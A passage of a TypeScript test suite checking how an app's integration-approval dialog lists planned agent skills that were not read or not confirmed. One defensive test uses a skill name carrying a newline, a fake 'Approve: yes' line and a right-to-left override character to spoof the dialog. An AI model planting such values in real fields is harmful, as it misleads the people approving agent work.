		const other = harness({ revert: () => json(200, { applied: true, split: splitView({ id: "split-2" }) }) });
		await expect(other.revert({ splitId: "split-1" })).resolves.toMatchObject({ code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
	});
});

// LADO fork: the planned skills the run's sessions did not read, or that
// LADO could not confirm they read (#236), show in the integration
// confirmation as one line after the task. They hold nothing back.
describe("approving an integration with skill use", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	type SkillUse = components["schemas"]["LadoSkillUseResponse"];
	type Skill = SkillUse["sessions"][number]["skills"][number];
	const session = (skills: Skill[], overrides: Partial<SkillUse["sessions"][number]> = {}): SkillUse["sessions"][number] => ({
		sessionId: "demo-7",
		role: "integration",
		scannedAt: "2026-12-20T09:00:00Z",
		skills,
		extra: [],
		...overrides,
	});
	const skill = (name: string, state: Skill["state"]): Skill => ({ name, path: `.claude/skills/${name}/SKILL.md`, state });

	// One approval with the skill-use answer given, which goes through.
	async function confirmation(body: unknown, locale: AppLocale = "en") {
		const skillUse = typeof body === "function" ? (body as () => Response) : () => json(200, body);
		const harness = setup({ locale: () => locale }, { skillUse });
		await expect(harness.approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		return harness;
	}

	it("reads the run's skill use after the dry run and adds no line when every planned skill was read or none was named", async () => {
		const bodies: unknown[] = [
			{ sessions: [] },
			{ sessions: [session([skill("verify", "read")])] },
			// Skills read beyond the plan are the block's, not the dialog's.
			{ sessions: [session([], { extra: [{ name: "bug-triage", state: "not_read" }] })] },
		];
		for (const body of bodies) {
			const { calls, dialog } = await confirmation(body);
			const lines = dialogOptions(dialog).detail?.split("\n") ?? [];
			expect(lines.slice(0, 2), JSON.stringify(body)).toEqual(["Task: Fix the flaky login test", "Head: 1234567890ab"]);
			expect(calls.map(({ url, init }) => [init.method, new URL(url).pathname])).toEqual([
				["GET", executionPath],
				["POST", `${executionPath}/integration-approve`],
				["GET", `${executionPath}/skill-use`],
				["POST", `${executionPath}/integration-approve`],
			]);
		}
	});

	it("names the skills not read and not confirmed across every session of the run, each once", async () => {
		const secondLine = async (body: unknown) => {
			const { dialog } = await confirmation(body);
			return dialogOptions(dialog).detail?.split("\n")[1];
		};
		expect(
			await secondLine({
				sessions: [
					session([skill("verify", "not_read"), skill("bug-triage", "read")], { role: "part", partId: "api" }),
					session([skill("verify", "not_read"), skill("bug-triage", "not_read")]),
				],
			}),
		).toBe("Skills not read: verify, bug-triage");
		expect(await secondLine({ sessions: [session([skill("ao-desktop-dev", "unconfirmed")], { scannedAt: undefined, problem: "the transcript is gone" })] })).toBe(
			"Skills LADO could not confirm were read: ao-desktop-dev",
		);
		// A skill not read in one session and not confirmed in another counts as not read.
		expect(
			await secondLine({
				sessions: [
					session([skill("verify", "unconfirmed"), skill("ao-desktop-dev", "unconfirmed")], { role: "part", partId: "ui" }),
					session([skill("verify", "not_read")]),
				],
			}),
		).toBe("Skills not read: verify; not confirmed: ao-desktop-dev");
		// A state LADO does not name, or a skill without a name, gets nothing.
		expect(await secondLine({ sessions: [session([skill("verify", "maybe" as Skill["state"]), skill("", "not_read")])] })).toBe(
			"Head: 1234567890ab",
		);
	});

	it("writes up to three names of each kind and the rest as a count, each name cleaned", async () => {
		const many = ["a", "b", "c", "d", "e"].map((name) => skill(`skill-${name}`, "not_read"));
		const { dialog } = await confirmation({
			sessions: [session([...many, skill("u-1", "unconfirmed"), skill("u-2", "unconfirmed"), skill("u-3", "unconfirmed"), skill("u-4", "unconfirmed")])],
		});
		expect(dialogOptions(dialog).detail?.split("\n")[1]).toBe(
			"Skills not read: skill-a, skill-b, skill-c and 2 more; not confirmed: u-1, u-2, u-3 and 1 more",
		);

		const long = "x".repeat(300);
		const cleaned = await confirmation({ sessions: [session([skill(`verify\nApprove: yes‮${long}`, "not_read")])] });
		const lines = dialogOptions(cleaned.dialog).detail?.split("\n") ?? [];
		expect(lines[1]).toBe(`Skills not read: ${Array.from(`verify Approve: yes ${long}`).slice(0, 120).join("")}…`);
		expect(lines.some((line) => line.startsWith("Approve"))).toBe(false);
	});

	it("says the skills are not confirmed when skill use cannot be loaded, and still approves", async () => {
		const failures: (() => Response)[] = [
			() => json(500, { error: "internal", code: "LADO_SKILL_USE_FAILED", message: "boom" }),
			() => json(200, {}),
			() => json(200, { sessions: "none" }),
			() => json(200, { sessions: [{ sessionId: "demo-7", skills: "verify" }] }),
			() => {
				throw new Error("daemon gone");
			},
		];
		for (const route of failures) {
			const { calls, dialog } = await confirmation(route);
			expect(dialogOptions(dialog).detail?.split("\n").slice(0, 3)).toEqual([
				"Task: Fix the flaky login test",
				"LADO could not load skill use, so it is not confirmed whether the planned skills were read.",
				"Head: 1234567890ab",
			]);
			expect(calls.at(-1)?.init.method).toBe("POST");
			expect(calls).toHaveLength(4);
		}
	});

	it("words the line from main's catalog in the current language", async () => {
		const ko = trayCatalogs.ko;
		const { dialog } = await confirmation({ sessions: [session([skill("verify", "not_read")])] }, "ko");
		expect(dialogOptions(dialog).detail?.split("\n")[1]).toBe(ko["lado.presence.integration.skillsNotRead"].replace("{{names}}", "verify"));
		const failed = await confirmation(() => json(500, {}), "ko");
		expect(dialogOptions(failed.dialog).detail?.split("\n")[1]).toBe(ko["lado.presence.integration.skillsLoadFailed"]);
	});
});
